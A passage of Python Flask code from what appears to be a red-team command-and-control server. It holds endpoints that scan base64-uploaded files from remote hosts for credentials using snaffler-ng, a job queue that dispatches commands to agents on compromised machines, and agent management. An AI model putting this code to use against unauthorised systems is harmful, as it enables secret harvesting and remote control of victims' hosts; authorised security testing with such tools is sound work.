            _snaffler_save_findings(scan_id, matched)

            return jsonify({"matched": matched, "needs_content": needs_content})

        @app.route("/snaffler/content", methods=["POST"])
        def snaffler_content_api():
            try:
                from snaffler import Snaffler, FileCheckStatus
            except ImportError:
                return jsonify({"error": "snaffler-ng not found — install it (pip install snaffler-ng)"}), 500

            data = request.get_json(silent=True) or {}
            files = data.get("files")
            if not files or not isinstance(files, list):
                return jsonify({"error": "missing or invalid files"}), 400

            scan_id = data.get("scan_id")
            options = data.get("options") or {}
            snaf_kwargs = {k: v for k, v in options.items() if k in ("min_interest", "max_read_bytes")}
            raw_exclude = options.get("exclude_unc") or []
            if not isinstance(raw_exclude, list):
                return jsonify({"error": "exclude_unc must be a list"}), 400
            exclude_globs = [_normalize_win_path(g).lower() for g in raw_exclude]
            snaf = Snaffler(**snaf_kwargs)

            _snaffler_log(scan_id, f"content: scanning {len(files)} files")

            matched = []
            for entry in files:
                path = entry.get("path", "")
                size = entry.get("size", 0) or 0
                mtime = _parse_mtime(entry.get("mtime", 0))
                content_b64 = entry.get("content_b64", "")
                if not path or not content_b64:
                    continue
                norm_lower = _normalize_win_path(path).lower()
                if exclude_globs and any(fnmatch.fnmatch(norm_lower, g) for g in exclude_globs):
                    continue
                try:
                    content = base64.b64decode(content_b64)
                except Exception:
                    continue
                # Re-run check_file to get prior context for scan_content
                norm = _normalize_win_path(path)
                prior = snaf.check_file(norm, size, mtime)
                fr = snaf.scan_content(content, prior=prior,
                                       file_path=norm, size=size,
                                       mtime_epoch=mtime)
                if fr is not None:
                    matched.append(_file_result_to_dict(fr, path, size))

            _snaffler_log(scan_id, f"content result: {len(matched)} matched from {len(files)} files")
            _snaffler_save_findings(scan_id, matched)

            return jsonify({"matched": matched})

        # === SPA STATIC SERVING ===

        dist = self.dist_dir

        @app.route("/")
        def serve_index():
            return send_from_directory(str(dist), "index.html")

        @app.route("/<path:path>")
        def serve_spa(path):
            # Serve the file if it exists, otherwise fall back to index.html (SPA routing)
            # Resolve to prevent path traversal information leak via .is_file()
            candidate = (dist / path).resolve()
            if str(candidate).startswith(str(dist.resolve()) + os.sep) and candidate.is_file():
                return send_from_directory(str(dist), path)
            return send_from_directory(str(dist), "index.html")

    def enqueue(self, cmd: str, agent_id: str):
        """Add a new job to the queue."""
        jid = str(uuid4())
        rec = {
            "id": jid,
            "op": cmd,
            "agent_id": agent_id,
            "status": "pending",
            "created_at": now(),
            "dispatched_at": None,
            "completed_at": None
        }
        self.jobs[jid] = rec
        self.queue.append(jid)
        self.db.save_job(rec)
        return jid

    def delete_agent(self, agent_id):
        """Delete an agent by ID or index."""
        if agent_id.isdigit():
            idx = int(agent_id)
            keys = list(self.agents.keys())
            if 1 <= idx <= len(keys):
                agent_id = keys[idx - 1]
            else:
                print(colored(f"[ERR] no such agent index: {agent_id}", "red"))
                return
        if agent_id in self.agents:
            info = self.agents.pop(agent_id)
            print(colored("[DEL]", "red"),
                  f"Removed {info['username']}@{info['hostname']} pid={info.get('pid', '?')} id={agent_id[:8]}")
        else:
            print(colored(f"[ERR] no such agent: {agent_id}", "red"))
            return
